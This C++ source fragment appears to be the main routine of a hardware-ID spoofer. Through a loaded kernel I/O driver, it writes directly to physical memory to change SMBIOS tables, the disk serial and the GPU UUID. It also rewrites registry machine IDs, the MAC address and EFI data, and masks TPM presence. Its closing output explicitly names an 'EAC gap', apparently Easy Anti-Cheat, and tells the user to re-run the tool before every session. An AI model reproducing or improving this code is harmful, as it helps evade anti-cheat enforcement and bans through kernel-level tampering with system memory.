        std::vector<uint8_t> page(0x1000, 0), chk(0x1000, 0);
        bool ok = io.ReadPhys(0x100000, page.data(), 0x1000);
        bool wok = ok && io.WritePhys(0x100000, page.data(), 0x1000);
        bool rok = wok && io.ReadPhys(0x100000, chk.data(), 0x1000);
        bool same = rok && memcmp(page.data(), chk.data(), 0x1000) == 0;
        printf("[%s] phys self-test: read=%d write=%d reread=%d same=%d (page0x100000 first bytes %02x %02x %02x %02x)\n",
               same ? "+" : "!", ok, wok, rok, same, page[0], page[1], page[2], page[3]);
    }

    // raw SMBIOS table from firmware (used by UEFI locator and as RAM-map fallback)
    std::vector<uint8_t> rsmb;
    {
        UINT rsize = GetSystemFirmwareTable('RSMB', 0, nullptr, 0);
        std::vector<uint8_t> raw(rsize);
        if (rsize > 8 && GetSystemFirmwareTable('RSMB', 0, raw.data(), rsize) == rsize) {
            uint32_t tlen = 0; memcpy(&tlen, raw.data() + 4, 4);
            if (tlen > 0 && 8 + (size_t)tlen <= rsize) rsmb.assign(raw.begin() + 8, raw.begin() + 8 + tlen);
        }
        printf("[*] GetSystemFirmwareTable(RSMB) raw_size=%u table_len=%u first_type=%u\n", rsize, (unsigned)rsmb.size(), rsmb.empty() ? 255 : rsmb[0]);
    }

    // RAM map: registry ResourceMap; fallback SMBIOS Type 19; abort before any scan if neither
    const char* ramSource = "registry";
    if (!GetRamMapRegistry(g_ram)) {
        ramSource = "smbios19";
        if (!GetRamMapSmbios19(rsmb, g_ram)) {
            printf("[!] no RAM map available — refusing to blindly walk physical memory; aborting before any scan\n");
            io.Close(); CleanupDriver();
            return 1;
        }
    }
    PrintRamMap(ramSource);

    // 1. SMBIOS: legacy anchor first, else UEFI firmware-table locator over RAM-map ranges (1 GB, expand on 0)
    SmbiosLoc loc;
    if (FindSmbiosLegacy(io, loc)) {
        printf("[+] SMBIOS table (legacy anchor) phys=0x%llX size=%u\n", loc.TablePhys, loc.TableSize);
        std::vector<uint8_t> table(loc.TableSize);
        if (io.ReadPhys(loc.TablePhys, table.data(), loc.TableSize) && PatchSmbiosBuffer(table))
            printf("[+] SMBIOS Type 1/2/4 patched: %s\n", io.WritePhys(loc.TablePhys, table.data(), loc.TableSize) ? "written" : "write failed");
    } else {
        printf("[*] legacy SMBIOS anchor not present (UEFI) — locating firmware table copies in RAM-model ranges\n");
        ULONG n = FindAndPatchSmbiosUefi(io, rsmb, 0x1000ULL, 0x40000000ULL);
        if (n == 0) { printf("[*] 0 SMBIOS copies in 0x1000-0x40000000 - expanding locate to 0x40000000-0x80000000\n"); n = FindAndPatchSmbiosUefi(io, rsmb, 0x40000000ULL, 0x80000000ULL); }
        if (n == 0) { printf("[*] 0 SMBIOS copies in 0x40000000-0x80000000 - expanding locate to 0x80000000-0x100000000\n"); n = FindAndPatchSmbiosUefi(io, rsmb, 0x80000000ULL, 0x100000000ULL); }
        if (n > 0) printf("[+] SMBIOS Type 1/2/4 patched in %u physical cop%s\n", n, n == 1 ? "y" : "ies");
        else printf("[!] SMBIOS table copy not found in RAM-map ranges below 4 GB\n");
    }

    // 2. Disk serial
    PatchDiskSerial(io);

    // 3. GPU UUID
    PatchGpuUuid(io);

    // 4. Registry mirrors
    PatchRegistryMirrors();
    printf("[+] Registry mirrors aligned (MachineGuid/ProductId/HwProfileGuid/MachineId)\n");

    // 5. MAC
    PatchMacAddress();

    // 6. EFI runtime
    PatchEfiRuntime(io);

    // 7. TPM presence mask
    MaskTpmPresence();

    printf("[*] scan totals: timeouts=%llu errors=%llu\n", (unsigned long long)g_scanTimeouts, (unsigned long long)g_scanErrors);
    io.Close();
    CleanupDriver();
    printf("[+] MyIo64 stopped and removed\n\n");
    printf("[!] Consistency note:\n");
    printf("    SMBIOS/disk/GPU patches are in physical memory — volatile, lost on reboot.\n");
    printf("    Registry/MAC are persistent.\n");
    printf("    After reboot without re-run: registry=spoofed, SMBIOS/disk=real — EAC gap.\n");
    printf("    Re-run before every session, or restore registry before reboot.\n");
    return 0;
}
